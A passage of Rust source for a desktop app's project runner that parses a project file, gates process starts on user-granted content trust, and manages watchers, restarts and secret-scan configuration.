//! Project/process lifecycle runner — the thin Tauri glue over `project-model`
//!. All pure logic (the `chappa.yml` parse/containment, trust hash,
//! status mapping incl. the 500ms-alive rule, restart backoff, the
//! restart_when_changed watcher, projects.json CRUD) lives and is tested in
//! `project-model`; this module only wires it to the terminal registry,
//! the frontend commands, and the lifecycle semantics that need a live child.
//!
//! ## Execution profile (DECIDED 2026-08-05)
//! A project-file `command` line runs via `cmd /C <command>` on Windows and
//! `sh -c <command>` elsewhere. This is deliberately a DIFFERENT path from
//! interactive terminals, which use `default_shell()` in commands.rs
//! (pwsh/powershell PATH probe / `$SHELL`). Rationale: the documented
//! execution profile runs yml command lines through cmd.exe, matching what
//! other project runners do. `py app/summarize.py` is a plain command line
//! for `cmd /C`, not an interactive pwsh session.
//!
//! ## Frontend-driven spawns (schema-forced)
//! `open_project` loads the yml, builds per-process runtime state (status
//! `stopped`, nothing spawned) and reports the trust gate; the actual spawns
//! are initiated by the frontend via `start_project_process`, which supplies
//! the per-terminal frames Channel the registry needs (a webview-only
//! artifact — the Rust side cannot fabricate one). After a Run on the trust
//! gate the frontend starts every `auto_start` process. Auto_restart respawns
//! REUSE the same registry TermId and frames Channel, so the frontend panel
//! survives restarts without re-subscribing. The S/A/P project chords are
//! frontend loops over `start_project_process` / `stop_project_process`
//! (each iteration supplies its own Channel), not Rust bulk commands — the
//! `Vec<Channel>` shape was too fragile.

use std::collections::{BTreeMap, HashMap};
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::mpsc::Receiver;
use std::sync::{Arc, Condvar, Mutex};
use std::time::{Duration, Instant};

use indexmap::IndexMap;
use project_model::backoff::RestartBackoff;
#[cfg(test)]
use project_model::hash;
use project_model::projects::{ProcessOverride, ProjectStore};
use project_model::records::{RecordKind, Run, RunHead, TailKind};
use project_model::settings::{split_command_line, Settings, EXEC_PROFILE_CMD, EXEC_PROFILE_SH};
use project_model::status::{Lifecycle, ProcessEvent, RUNNING_AFTER_MS};
use project_model::watcher::{ChangeMatcher, RecursiveMode, RestartWatcher};
use project_model::writeback;
use project_model::yml::{CommandLine, ProcessDef, ProjectYml};
use serde::{Deserialize, Serialize};
use stack_core::safety::secrets::config::ProjectScanConfig;
use tauri::ipc::{Channel, InvokeResponseBody};
use tauri::{AppHandle, Emitter, State};
use term_core::actor::epoch_ms;
use term_core::pty::PtySpec;
use term_core::status::ProcessStatus;
use term_core::stop::StopControl;

use crate::coordination::Coordination;
use crate::records::RunLedger;
use crate::registry::{
    actor_config, emit_created, AppCreatedBroadcast, ChannelSink, CommandOwner, CreatedEvent,
    ExitHandler, GracefulStop, RecordBinding, Registry, TermId,
};
use crate::roots::{Root, RootKind};
use crate::scan_config::ScanConfigSource;
use crate::settings::SettingsState;
use crate::sources::Sources;

/// One open project: the parsed yml (fresh at open), the trust hash, and the
/// per-process runtime state. Display name/icon are not duplicated here — the
/// DTOs read them from the yml/store at open time.
struct ProjectRuntime {
    root: PathBuf,
    yml_hash: String,
    /// The project file's bytes as last loaded (`None`: no file), so a
    /// reload can tell an edit of the `name:` line alone from any other.
    loaded_bytes: Option<Vec<u8>>,
    processes: IndexMap<String, ProcessRuntime>,
    /// The reason the LAST reload of chappa.yml failed, or `None` while
    /// the file parses. While set, every mutation command refuses (the
    /// write-back also re-checks by loading fresh) and the UI shows it.
    load_error: Option<String>,
    /// The project-file watcher (non-recursive, debounced). Its consumer
    /// thread reloads the project; dropping this ends the thread.
    _yml_watcher: Option<RestartWatcher>,
    /// The project's git worktrees (cwd roots), listed on demand and kept
    /// for [`WORKTREE_CACHE_TTL`]; dropped on every project-file reload.
    worktrees: Option<WorktreeCache>,
    /// The project's own gitleaks config as the gates get it
    /// ([`crate::scan_config`]): pinned at the hash last trusted, which it
    /// keeps while a change waits for trust (the scans then see the hash
    /// differ and fall back), or named with why it is not used.
    scan_config: ProjectScanConfig,
    /// A watcher on that config file (it may live outside the folder the
    /// project-file watcher sees), so an edit re-prompts like an edit of
    /// `chappa.yml` does. Rebuilt when the file named changes.
    scan_config_watcher: Option<(PathBuf, RestartWatcher)>,
    /// Watchers on the folders of the files the trust covers by content
    /// (the commands' scripts, the files a stack runs on its
    /// own), so changing one re-prompts while the project is open, like an
    /// edit of `chappa.yml` does. Rebuilt when the set of folders changes.
    content_watchers: ContentWatchers,
}

/// The files watched for changes because a trust covers them by content
/// (grouped by folder, names as literal globs), and their watchers.
#[derive(Default)]
pub(crate) struct ContentWatchers {
    groups: Vec<(PathBuf, Vec<String>)>,
    _watchers: Vec<RestartWatcher>,
}

/// The most folders one content watch covers; past it the rest are noticed
/// at the next load of the definition.
const CONTENT_WATCH_CAP: usize = 32;

/// Watch `paths` (one non-recursive watcher per folder, at most
/// [`CONTENT_WATCH_CAP`]), handing each watcher's change receiver to
/// `consume`; `prev` is kept as it is when it watches the same files.
pub(crate) fn watch_covered(
    prev: ContentWatchers,
    paths: &[PathBuf],
    mut consume: impl FnMut(std::sync::mpsc::Receiver<()>),
) -> ContentWatchers {
    let mut by_folder: std::collections::BTreeMap<PathBuf, Vec<String>> = Default::default();
    for p in paths {
        if let (Some(dir), Some(name)) = (p.parent(), p.file_name()) {
            if dir.is_dir() {
                let names = by_folder.entry(dir.to_path_buf()).or_default();
                let glob = glob_literal(&name.to_string_lossy());
                if !names.contains(&glob) {
                    names.push(glob);
                }
            }
        }
    }
    let groups: Vec<(PathBuf, Vec<String>)> =
        by_folder.into_iter().take(CONTENT_WATCH_CAP).collect();
    if groups == prev.groups {
        return prev;
    }
    drop(prev);
    let mut watchers = Vec::new();
    for (dir, names) in &groups {
        let matcher = ChangeMatcher::new(dir.clone(), names);
        if let Ok((w, rx)) =
            RestartWatcher::start_with_mode(dir.clone(), matcher, RecursiveMode::NonRecursive)
        {
            consume(rx);
            watchers.push(w);
        }
    }
    ContentWatchers {
        groups,
        _watchers: watchers,
    }
}

/// The files the trust covers by content, as absolute paths: the
/// commands' (`scripts`, keyed relative to `root`) and each
/// stack runner's unattended ones (keyed relative to the folder it serves).
pub(crate) fn covered_paths(
    root: &Path,
    scripts: &stack_core::content_trust::ContentSet,
    stacks: &[crate::stack_trust::StackSource],
) -> Vec<PathBuf> {
    // A key may lead up out of the folder (a workspace's lockfile above
    // the project): folded here, so the watcher sees the real folder.
    let mut out: Vec<PathBuf> = scripts
        .entries()
        .map(|(k, _)| {
            let mut p = root.to_path_buf();
            for part in k.split('/') {
                if part == ".." {
                    p.pop();
                } else {
                    p.push(part);
                }
            }
            p
        })
        .collect();
    for s in stacks {
        if let Ok(Some(t)) = &s.definition {
            out.extend(t.unattended.entries().map(|(k, _)| s.folder.join(k)));
        }
    }
    out
}

/// The project's watchers for `paths` ([`watch_covered`]). Each change
/// goes through the same reload as a `chappa.yml` edit, which re-hashes and
/// asks when the trust no longer covers what is there.
fn content_watchers_for(
    app: Option<AppHandle>,
    projects: Arc<Mutex<Inner>>,
    registry: Registry,
    id: u32,
    prev: ContentWatchers,
    paths: &[PathBuf],
) -> ContentWatchers {
    let Some(app) = app else {
        return ContentWatchers::default();
    };
    watch_covered(prev, paths, |rx| {
        start_yml_reload_consumer(projects.clone(), registry.clone(), app.clone(), id, rx)
    })
}

/// One `git worktree list` result and when it was taken.
struct WorktreeCache {
    paths: Vec<PathBuf>,
    listed_at: Instant,
}

/// How long a worktree listing stands before the next cwd check lists
/// again. A worktree added from a shell shows up within this.
pub const WORKTREE_CACHE_TTL: Duration = Duration::from_secs(60);

/// One process of an open project. Status lives in `lifecycle` (project-model,
/// including the 500ms-alive tick); the registry entry is reached through
/// `term_id`, which is STABLE across auto-restarts so the frontend panel and
/// frames channel stay bound to one id.
struct ProcessRuntime {
    def: ProcessDef,
    lifecycle: Lifecycle,
    term_id: Option<TermId>,
    exit_code: Option<i32>,
    backoff: RestartBackoff,
    /// The frontend's frames channel, retained so auto_restart can respawn
    /// into the SAME terminal id/channel without the webview re-subscribing.
    channel: Option<Channel<InvokeResponseBody>>,
    /// The restart_when_changed watcher, kept alive for the process's
    /// lifetime. Dropping it (project close/remove) stops notify, which
    /// disconnects the debounce channel and ends the consumer thread.
    watcher: Option<RestartWatcher>,
    /// The debounced restart-signal stream (`None` when the yml lists no
    /// patterns or every glob was invalid).
    watcher_rx: Option<Receiver<()>>,
    /// True once the watcher-signal consumer thread is running. Started at
    /// the FIRST spawn; respawns never spawn a second consumer.
    watcher_started: bool,
    spawned_at: Instant,
    /// Incremented on every spawn/stop/restart; a scheduled auto-restart or a
    /// debounced watcher restart carries the generation it was scheduled
    /// under and bails if a user action superseded it while it waited.
    generation: u32,
    /// For a command that starts the stack runner: the definition hash the
    /// person last trusted, which every launch passes on
    /// ([`crate::stack_trust`]). `None` = nothing trusted yet. It stays
    /// put while a changed definition waits for trust, so a restart in the
    /// meantime still runs nothing new.
    trusted_definition: Option<String>,
    /// For a stack runner: the project's own gitleaks config with the hash
    /// it was trusted at, which every launch passes on (see
    /// [`ProjectRuntime::scan_config`]).
    scan_config: ProjectScanConfig,
    /// A clean stop is under way: the row reads "Stopping…" and a start
    /// waits for it, so the next run finds its ports free.
    stopping: bool,
    /// A restart (files changed, or an auto-restart) is under way, begun
    /// under this generation: the old run gets a short clean stop before
    /// the new one starts. Another restart meanwhile adds nothing, and a
    /// Stop meanwhile turns it into that stop.
    restarting: Option<u32>,
}

#[derive(Clone, Default)]
pub struct Projects {
    inner: Arc<Mutex<Inner>>,
}

struct Inner {
    store: Option<ProjectStore>,
    runtimes: HashMap<u32, ProjectRuntime>,
    /// Signalled whenever ANY process's `term_id`, lifecycle status or
    /// `generation` changes, so `control_start` can park on it instead of
    /// re-locking every 50ms. Paired with the mutex that wraps this `Inner`,
    /// so a waiter checking its predicate under the lock cannot miss a
    /// signal. Held behind an `Arc` because most write paths only ever see a
    /// `&mut Inner` (the guard), never the `Projects` handle — those call
    /// [`Inner::notify_changed`] directly.
    ///
    /// EVERY mutation of those three fields must notify. A missed signal does
    /// not corrupt anything (the wait is still deadline-bounded), but it
    /// degrades a start into a spurious `pending: true`.
    changed: Arc<Condvar>,
    app: Option<AppHandle>,
    /// The app settings, so spawns can resolve `default_exec_profile`
    /// and seed the per-actor controls. A clone of the managed state (its own
    /// mutex), locked only for a `snapshot()` and never in the reverse order
    /// — `set_settings` takes settings → registry, never projects.
    settings: SettingsState,
    shutting_down: bool,
    /// The run ledger (coordination.db) a command's runs are written to.
    /// Held here because the record head is written under THIS lock (the
    /// records service cannot be called back into from here); the ledger
    /// has its own connection mutex. Inert by default (tests).
    ledger: RunLedger,
    /// The source registry: a `source:` command gets its address and token
    /// from it at spawn and reports back when the process is gone. A clone
    /// of the managed state; locked only after this lock, never before.
    sources: Sources,
    /// The standing agent settings warnings (their own mutex; never locked
    /// while this one is held).
    agent_settings: crate::agent_settings::AgentSettingsWarnings,
}

impl Default for Inner {
    fn default() -> Self {
        Self {
            store: None,
            runtimes: HashMap::new(),
            changed: Arc::new(Condvar::new()),
            app: None,
            settings: SettingsState::default(),
            shutting_down: false,
            ledger: RunLedger::default(),
            sources: Sources::default(),
            agent_settings: Default::default(),
        }
    }
}

impl Inner {
    /// Wake anything parked on [`Inner::changed`] (today: `control_start`).
    /// Callable from a write path that only holds the guard; safe to call
    /// while still holding the lock — the waiter re-checks its predicate
    /// under the same mutex, so an extra wake is a no-op and a missing one is
    /// the only real bug.
    fn notify_changed(&self) {
        self.changed.notify_all();
    }

    /// The settings a launch uses: the snapshot, with a Settings ▸ Security
    /// gitleaks config that lies inside an open project folder dropped (it
    /// is refused: see [`crate::scan_config::settings_config`]).
    fn launch_settings(&self) -> Settings {
        let mut settings = self.settings.snapshot();
        let roots: Vec<&Path> = self.runtimes.values().map(|r| r.root.as_path()).collect();
        settings.secret_scan_config = crate::scan_config::settings_config(&settings, roots)
            .map(|p| p.display().to_string())
            .unwrap_or_default();
        settings
    }
}

/// Why a control-surface project call failed. The HTTP layer maps VARIANTS to
/// status codes (`control_http::project_response`); it used to sniff
/// substrings of the message ("not open", "no process"), so a reworded error
/// silently changed the status code. `Display` reproduces those exact
/// messages, and `From<ControlError> for String` keeps the Tauri commands —
/// which answer `Result<_, String>` — working with plain `?`.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum ControlError {
    /// No project with that id, or no process by that name inside it.
    NotFound(String),
    /// The project exists but is not OPEN in the app, so it has no runtime to
    /// act on (chappa-ai can only drive processes of an open project).
    NotOpen(String),
    /// The project's loaded content is not the trusted content, so none of
    /// its commands may start until the trust prompt is answered with Run.
    Untrusted(String),
    /// Everything else: store not initialized, poisoned state, spawn failure.
    Internal(String),
}

impl ControlError {
    fn no_project(id: u32) -> Self {
        ControlError::NotFound(format!("no such project: {id}"))
    }

    fn no_process(name: &str, id: u32) -> Self {
        ControlError::NotFound(format!("no process `{name}` in project {id}"))
    }

    fn not_open(id: u32) -> Self {
        ControlError::NotOpen(format!("project {id} is not open"))
    }

    fn untrusted(name: &str) -> Self {
        ControlError::Untrusted(format!(
            "{UNTRUSTED_START}: `{name}` is defined by this project's chappa.yml, which is not \
             the trusted content; answer the project's trust prompt with Run first"
        ))
    }
}

/// The lead of a start refused because the project's content is not
/// trusted; the webview matches it to offer the trust prompt.
pub const UNTRUSTED_START: &str = "not trusted";

/// Whether project `id`'s LOADED content is the trusted content.
///
/// A start runs a definition from the project folder, which anyone who can
/// write there controls. The trust prompt is the one place the person sees
/// what auto-starts; answering Skip (or closing it) leaves the content
/// untrusted, and so does an edit the reload gate has not been answered
/// for. Without this check a row click, a record start or the control
/// route would still run those definitions: none of them shows the command
/// first. So: no start of any command while the content is not trusted.
fn content_trusted(inner: &Inner, id: u32) -> bool {
    loaded_content_trusted(
        inner.store.as_ref(),
        id,
        inner.runtimes.get(&id).map(|r| r.yml_hash.as_str()),
    )
}

/// Whether `hash` is project `id`'s trusted content: the store's record
/// names it, and while the security key gate is on, the person's signed
/// grant for exactly that content still verifies. The record alone is a
/// line in a file anything running as the person can write; the grant is
/// signed by a key it does not hold.
pub(crate) fn trusted_content(store: &ProjectStore, id: u32, hash: &str) -> bool {
    store.is_trusted(id, hash)
        && store.get(id).is_some_and(|p| {
            crate::touch_gate::granted(
                person_gate::grant::ActionKind::TrustProject,
                &crate::touch_gate::project_target(&p.path),
                hash,
            )
        })
}

/// [`content_trusted`] on its parts: `loaded` is the open project's
/// loaded content hash (`None`: not open, nothing to start).
fn loaded_content_trusted(store: Option<&ProjectStore>, id: u32, loaded: Option<&str>) -> bool {
    match (store, loaded) {
        (Some(store), Some(hash)) => trusted_content(store, id, hash),
        _ => false,
    }
}

impl std::fmt::Display for ControlError {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            ControlError::NotFound(m)
            | ControlError::NotOpen(m)
            | ControlError::Untrusted(m)
            | ControlError::Internal(m) => f.write_str(m),
        }
    }
}

impl From<ControlError> for String {
    fn from(err: ControlError) -> String {
        err.to_string()
    }
}

/// Errors from the layers below (spec building, the registry spawn) are
/// internal by definition — the caller asked for something that exists.
impl From<String> for ControlError {
    fn from(message: String) -> Self {
        ControlError::Internal(message)
    }
}

/// A project's `broker:` section as the credential broker may use it.
#[derive(Debug, Clone)]
pub struct BrokerSection {
    pub id: u32,
    pub name: String,
    /// The section, when the file has one AND its content is the content
    /// the person trusted; `None` otherwise (an untrusted section allows
    /// nothing).
    pub section: Option<stack_core::yaml::Value>,
    /// The file has a section that is not trusted (yet).
    pub untrusted: bool,
}

impl Projects {
    /// Every project's `broker:` section (`only`: just that project), read
    /// from its `chappa.yml` and used only when that exact content is the
    /// trusted content: the stored trust record and, while the security key
    /// gate is on, the person's signed grant for it. A file edited since it
    /// was trusted gives no baseline until it is trusted again.
    pub fn trusted_broker_sections(&self, only: Option<u32>) -> Vec<BrokerSection> {
        let list: Vec<(u32, String, PathBuf)> = self
            .store_access(|s| {
                s.list()
                    .iter()
                    .filter(|p| only.is_none_or(|o| p.id == o))
                    .map(|p| (p.id, p.name.clone(), p.path.clone()))
                    .collect()
            })
            .unwrap_or_default();
        let mut out = Vec::new();
        for (id, name, root) in list {
            let Ok((yml, file_hash)) = ProjectYml::load_result_with_hash(&root) else {
                continue;
            };
            let Some(section) = yml.broker.clone() else {
                continue;
            };
            let hash = crate::stack_trust::project_trust_hash(
                &file_hash,
                &crate::stack_trust::stack_sources(&root, &yml.processes),
                ScanConfigSource::of(&root, &yml).as_ref(),
                &crate::stack_trust::command_scripts(&root, &yml.processes),
            );
            let trusted = self
                .store_access(|s| trusted_content(s, id, &hash))
                .unwrap_or(false);
            out.push(BrokerSection {
                id,
                name,
                section: trusted.then_some(section),
                untrusted: !trusted,
            });
        }
        out
    }
}

/// A project's `environments:` section as it is on disk now, with whether
/// that content is what the person trusted.
#[derive(Debug, Clone)]
pub struct EnvironmentsOnDisk {
    pub name: String,
    pub root: PathBuf,
    pub section: Option<stack_core::yaml::Value>,
    /// `None` while the file on disk is the trusted content (the stored
    /// record and, while the security key gate is on, the person's grant);
    /// why not otherwise.
    pub untrusted: Option<String>,
    /// The digest of the environments' commands' files as last trusted.
    pub trusted_scripts: Option<String>,
    /// The trust hash of the personal overlay as last trusted.
    pub trusted_overlay: Option<String>,
}

impl Projects {
    /// Project `id`'s environments section, read with the rest of the file
    /// in one read, and whether exactly that content is trusted: nothing of
    /// a section edited since it was trusted may run until it is trusted
    /// again.
    pub fn environments_on_disk(&self, id: u32) -> Result<EnvironmentsOnDisk, String> {
        let (name, root) = self
            .project_root(id)
            .ok_or_else(|| format!("there is no project {id}"))?;
        if !root.join(project_model::yml::CHAPPA_YML_NAME).exists() {
            // Nothing described; and with no trusted file, nothing of an
            // overlay runs either.
            return Ok(EnvironmentsOnDisk {
                untrusted: Some(format!(
                    "{name} has no {} to trust",
                    project_model::yml::CHAPPA_YML_NAME
                )),
                name,
                root,
                section: None,
                trusted_scripts: None,
                trusted_overlay: None,
            });
        }
        let (yml, _, bytes) =
            ProjectYml::load_with_bytes(&root).map_err(|e| format!("{name}: {e}"))?;
        let hash = crate::stack_trust::project_trust_hash(
            &project_model::yml::trust_file_hash(&bytes),
            &crate::stack_trust::stack_sources(&root, &yml.processes),
            ScanConfigSource::of(&root, &yml).as_ref(),
            &crate::stack_trust::command_scripts(&root, &yml.processes),
        );
        let (trusted, scripts, overlay) = self.store_access(|s| {
            let p = s.get(id);
            (
                trusted_content(s, id, &hash),
                p.and_then(|p| p.trusted_environment_scripts.clone()),
                p.and_then(|p| p.trusted_environment_overlay.clone()),
            )
        })?;
        let untrusted = (!trusted).then(|| {
            format!(
                "{name}'s {} is not trusted as it is now: open the project and answer its trust prompt with Run",
                project_model::yml::CHAPPA_YML_NAME
            )
        });
        Ok(EnvironmentsOnDisk {
            name,
            root,
            section: yml.environments,
            untrusted,
            trusted_scripts: scripts,
            trusted_overlay: overlay,
        })
    }

    /// Put `value` in place of environment `name` in project `id`'s file:
    /// the person confirmed a drafted update. The section is checked as a
    /// whole before anything is written. Trust carries across the write
    /// only when `carry_trust` (the update names the same commands as
    /// before) and the content on disk was trusted; otherwise the trust
    /// prompt asks again before anything in the file runs.
    pub fn write_environment(
        &self,
        id: u32,
        name: &str,
        value: stack_core::yaml::Value,
        carry_trust: bool,
    ) -> Result<(), String> {
        let mut inner = self.store()?;
        refuse_while_load_error(&inner, id)?;
        let was_trusted = if carry_trust {
            trusted_snapshot(&inner, id)
        } else {
            None
        };
        let base = was_trusted.as_ref().map(|s| s.file_hash.clone());
        writeback::apply_on(
            inner.store.as_mut().unwrap(),
            id,
            base.as_deref(),
            |_, yml| {
                let section = yml.environments.get_or_insert_with(|| {
                    stack_core::yaml::Value::Mapping(stack_core::yaml::Mapping::new())
                });
                section
                    .as_mapping_mut()
                    .ok_or_else(|| "environments: is not a map".to_owned())?
                    .insert(stack_core::yaml::Value::String(name.to_owned()), value);
                project_model::environments::parse(section).map(|_| ())
            },
        )?;
        trust_own_write(inner.store.as_mut().unwrap(), id, was_trusted.as_ref());
        Ok(())
    }
}

impl Projects {
    /// Called once from setup: point the store at the app-config dir, keep the
    /// handle for events, and start the 500ms-alive ticker.
    pub fn init(
        &self,
        app: &AppHandle,
        config_dir: PathBuf,
        settings: SettingsState,
        coordination: Coordination,
        sources: Sources,
    ) {
        // First-launch migration: every stored project materializes
        // `chappa.yml` from its store definitions, so the new project file
        // exists and nothing is lost — no user action and no behavior change
        // (same commands, same statuses). A project that had sync ON keeps its
        // chappa.yml untouched and un-watched; a project with no definitions
        // writes no file. A lasting chappa.yml that fails to parse logs here;
        // it surfaces in the UI on open, exactly as the load error.
        let mut store = ProjectStore::new(config_dir.join("projects.json"));
        if let Some(why) = store.load_error() {
            // The list is empty and nothing is written until the file
            // reads again; the person must know why their projects are gone.
            log::error!("the project list: {why}");
            show_load_error(app, why.to_owned());
        }
        match project_model::native::migrate(&mut store) {
            Ok(errors) => {
                for (id, e) in errors {
                    log::warn!("migration: project {id} chappa.yml failed to load: {e}");
                }
            }
            Err(e) => log::warn!("migration failed: {e}"),
        }
        let inner = self.inner.clone();
        {
            let mut guard = inner.lock().unwrap();
            guard.store = Some(store);
            guard.app = Some(app.clone());
            guard.settings = settings;
            guard.ledger = RunLedger::new(coordination);
            guard.sources = sources;
            guard.agent_settings = crate::agent_settings::AgentSettingsWarnings::at(
                config_dir.join(crate::agent_settings::STORE_FILE),
            );
            // The warnings kept from the last run: drop the ones resolved
            // while the app was closed, off the setup path.
            let warnings = guard.agent_settings.clone();
            let app = app.clone();
            std::thread::spawn(move || {
                let changed = warnings.revalidate();
                crate::agent_settings::emit(
                    Some(&app),
                    &warnings,
                    None,
                    Path::new(""),
                    &crate::agent_settings::Update {
                        new: Vec::new(),
                        changed,
                    },
                );
            });
            sweep_scan_scratch(
                guard
                    .store
                    .as_ref()
                    .map(|s| s.list().iter().map(|p| p.path.clone()).collect())
                    .unwrap_or_default(),
            );
        }
        spawn_ticker(inner);
    }

    /// A projects state over an explicit store and no app handle (tests,
    /// headless services): store operations work, anything that needs the
    /// window (starts, status events) answers a clear error.
    pub fn with_store(store: ProjectStore) -> Self {
        let this = Self::default();
        this.inner.lock().unwrap().store = Some(store);
        this
    }

    /// The source registry these projects launch their sources into (and
    /// whose data-safety blocks every agent spawn checks).
    pub fn sources(&self) -> Sources {
        self.inner
            .lock()
            .map(|inner| inner.sources.clone())
            .unwrap_or_default()
    }

    /// The standing agent settings warnings.
    pub fn agent_settings(&self) -> crate::agent_settings::AgentSettingsWarnings {
        self.inner
            .lock()
            .map(|inner| inner.agent_settings.clone())
            .unwrap_or_default()
    }

    /// Keep the agent settings warnings somewhere else (tests); the app's
    /// come in through [`Projects::init`].
    pub fn set_agent_settings(&self, warnings: crate::agent_settings::AgentSettingsWarnings) {
        if let Ok(mut inner) = self.inner.lock() {
            inner.agent_settings = warnings;
        }
    }

    /// Check for agent settings files git would commit in `project_root`,
    /// `extra` (an agent's folder) and every worktree of the project's
    /// stacks, and fold the result into the standing warnings. Runs git;
    /// call it off the lock and off the UI thread.
    pub fn check_agent_settings_now(
        &self,
        project_root: &Path,
        extra: &[PathBuf],
    ) -> crate::agent_settings::Update {
        let folders = crate::agent_settings::folders_for(project_root, extra);
        self.agent_settings().observe(project_root, &folders)
    }

    /// [`Projects::check_agent_settings_now`] on a thread of its own, then
    /// the warning (log + event) for what changed. Never blocks the caller
    /// and never blocks anything else: it only warns.
    pub fn check_agent_settings(
        &self,
        term_id: Option<u32>,
        project_root: PathBuf,
        extra: Vec<PathBuf>,
    ) {
        let this = self.clone();
        std::thread::spawn(move || {
            let update = this.check_agent_settings_now(&project_root, &extra);
            let app = this.inner.lock().ok().and_then(|i| i.app.clone());
            crate::agent_settings::emit(
                app.as_ref(),
                &this.agent_settings(),
                term_id,
                &project_root,
                &update,
            );
        });
    }

    /// Point a store-only projects state (tests, headless services) at a
    /// source registry; the app's comes in through [`Projects::init`].
    pub fn set_sources(&self, sources: Sources) {
        if let Ok(mut inner) = self.inner.lock() {
            inner.sources = sources;
        }
    }

    /// Run `f` against the store under the projects lock. The records
    /// service reaches the per-project records through this; `f` must not
    /// call back into `Projects`.
    pub fn store_access<T>(&self, f: impl FnOnce(&mut ProjectStore) -> T) -> Result<T, String> {
        let mut inner = self.store()?;
        let store = inner
            .store
            .as_mut()
            .ok_or_else(|| "projects store not initialized".to_owned())?;
        Ok(f(store))
    }

    /// App-exit: stop every project process, cancel all pending restarts, and
    /// make the registry's `shutdown_all` authoritative (no respawn race).
    pub fn shutdown(&self, registry: &Registry) {
        let mut inner = self.inner.lock().unwrap();
        inner.shutting_down = true;
        let mut closing = Vec::new();
        for runtime in inner.runtimes.values_mut() {
            for proc in runtime.processes.values_mut() {
                proc.generation += 1; // cancels any scheduled respawn
                if let Some(id) = proc.term_id.take() {
                    closing.push(id);
                }
                // Dropping the watcher stops notify → the consumer thread's
                // channel disconnects and it exits on its next recv.
                proc.watcher = None;
                proc.watcher_rx = None;
            }
        }
        inner.runtimes.clear();
        inner.notify_changed();
        // Closed after the lock is released: a close joins the terminal's
        // pump, which may be waiting on this lock to report an exit.
        drop(inner);
        for id in closing {
            registry.close(id);
        }
    }

    /// The shared state Arc. Helper threads (exit handlers, watcher
    /// consumers, the ticker) clone this so they can lock/re-lock without a
    /// Tauri `State`.
    fn arc(&self) -> Arc<Mutex<Inner>> {
        self.inner.clone()
    }

    /// Start every live stack runner of every open project again. The
    /// gitleaks config from Settings ▸ Security reaches a runner on its
    /// command line, so a changed value takes effect with a new launch
    /// (nothing else about the runner changes).
    pub fn relaunch_stack_runners(&self, registry: &Registry, app: &AppHandle) {
        let Ok(mut inner) = self.inner.lock() else {
            return;
        };
        let arc = self.arc();
        for (id, names) in live_stack_runners(&inner.runtimes) {
            relaunch_locked(&mut inner, registry, app, arc.clone(), id, &names);
        }
    }

    /// The project's own gitleaks config as the pre-agent scan gets it: the
    /// open project's pin, else (not open) what is on disk, pinned only when
    /// the stored trust covers it. [`ProjectScanConfig::None`] for no
    /// project or no config.
    pub fn scan_config_for(&self, id: Option<u32>) -> ProjectScanConfig {
        let Some(id) = id else {
            return ProjectScanConfig::None;
        };
        let root = {
            let Ok(inner) = self.inner.lock() else {
                return ProjectScanConfig::None;
            };
            if let Some(rt) = inner.runtimes.get(&id) {
                return rt.scan_config.clone();
            }
            match inner.store.as_ref().and_then(|s| s.get(id)) {
                Some(p) => p.path.clone(),
                None => return ProjectScanConfig::None,
            }
        };
        let Ok(yml) = ProjectYml::load_result(&root) else {
            return ProjectScanConfig::None;
        };
        let Some(scan) = ScanConfigSource::of(&root, &yml) else {
            return ProjectScanConfig::None;
        };
        let trusted = crate::stack_trust::trust_hash_on_disk(&root).is_some_and(|h| {
            self.inner
                .lock()
                .ok()
                .and_then(|i| i.store.as_ref().map(|s| trusted_content(s, id, &h)))
                .unwrap_or(false)
        });
        scan.pinned(trusted)
    }

    /// The folders of the open projects (a Settings gitleaks config inside
    /// one is refused).
    pub fn open_roots(&self) -> Vec<PathBuf> {
        self.inner
            .lock()
            .map(|i| i.runtimes.values().map(|r| r.root.clone()).collect())
            .unwrap_or_default()
    }

    /// Why a call that changes something through the stack runner `command`
    /// of project `id` (any of its runners when `None`) is refused: the
    /// definition on disk is not the one the person trusted, so the stack
    /// is read-only (acknowledgements included) until it is trusted again.
    /// `None` lets the call through: no stack runner, or a trusted one.
    pub fn stack_refusal(&self, id: u32, command: Option<&str>) -> Option<String> {
        // Copied out under the lock; the definitions are read off it.
        let (root, open) = {
            let inner = self.inner.lock().ok()?;
            let root = inner.store.as_ref()?.get(id)?.path.clone();
            let open = inner
                .runtimes
                .get(&id)
                .map(|rt| stack_runners_of(rt, command));
            (root, open)
        };
        stack_refusal_of(&root, open.as_deref(), command, |hash| {
            self.inner
                .lock()
                .ok()
                .and_then(|i| i.store.as_ref().map(|s| trusted_content(s, id, hash)))
                .unwrap_or(false)
        })
    }

    /// Why something the person did not start must not work in project
    /// `id` now: its folder's content (the project file, the stack
    /// definitions it serves, the commands' files) is not what the person
    /// trusted, as it hashes on disk at this moment, or nothing in it was
    /// ever trusted. `None` once it is the trusted content. The check is
    /// the trust prompt's own record and grant, so answering the prompt
    /// with Run is what lifts it; nothing here can trust a folder.
    pub fn content_trust_refusal(&self, id: u32) -> Option<String> {
        let (name, root) = match self.project_root(id) {
            Some(p) => p,
            None => return Some(format!("there is no project {id}")),
        };
        let shown = format!("{name} ({})", root.display());
        let Some(hash) = crate::stack_trust::trust_hash_on_disk(&root) else {
            return Some(format!(
                "{shown} has no project file that loads, so nothing in it is trusted"
            ));
        };
        let trusted = self
            .inner
            .lock()
            .ok()
            .and_then(|i| i.store.as_ref().map(|s| trusted_content(s, id, &hash)))
            .unwrap_or(false);
        (!trusted).then(|| {
            format!(
                "{shown} is not trusted as it is now: open the project and answer its trust prompt with Run"
            )
        })
    }

    /// The stack definitions a job of project `id` may run from, with
    /// the hash each was trusted at: the folders its stack runner commands
    /// serve (so the definition is part of the project's trust hash), and
    /// only while the project's content on disk is what the person
    /// trusted. Refused (with the reason) otherwise: a changed job asks for
    /// trust again before it runs.
    pub fn job_definitions(&self, id: u32) -> Result<Vec<(PathBuf, String)>, String> {
        let root = {
            let inner = self
                .inner
                .lock()
                .map_err(|_| "projects state poisoned".to_owned())?;
            inner
                .store
                .as_ref()
                .and_then(|s| s.get(id))
                .map(|p| p.path.clone())
                .ok_or_else(|| format!("no project {id}"))?
        };
        let (yml, file_hash) = ProjectYml::load_with_trust_hash(&root)
            .map_err(|e| format!("the project file does not load: {e}"))?;
        let stacks = crate::stack_trust::stack_sources(&root, &yml.processes);
        let served: Vec<(PathBuf, String)> = stacks
            .iter()
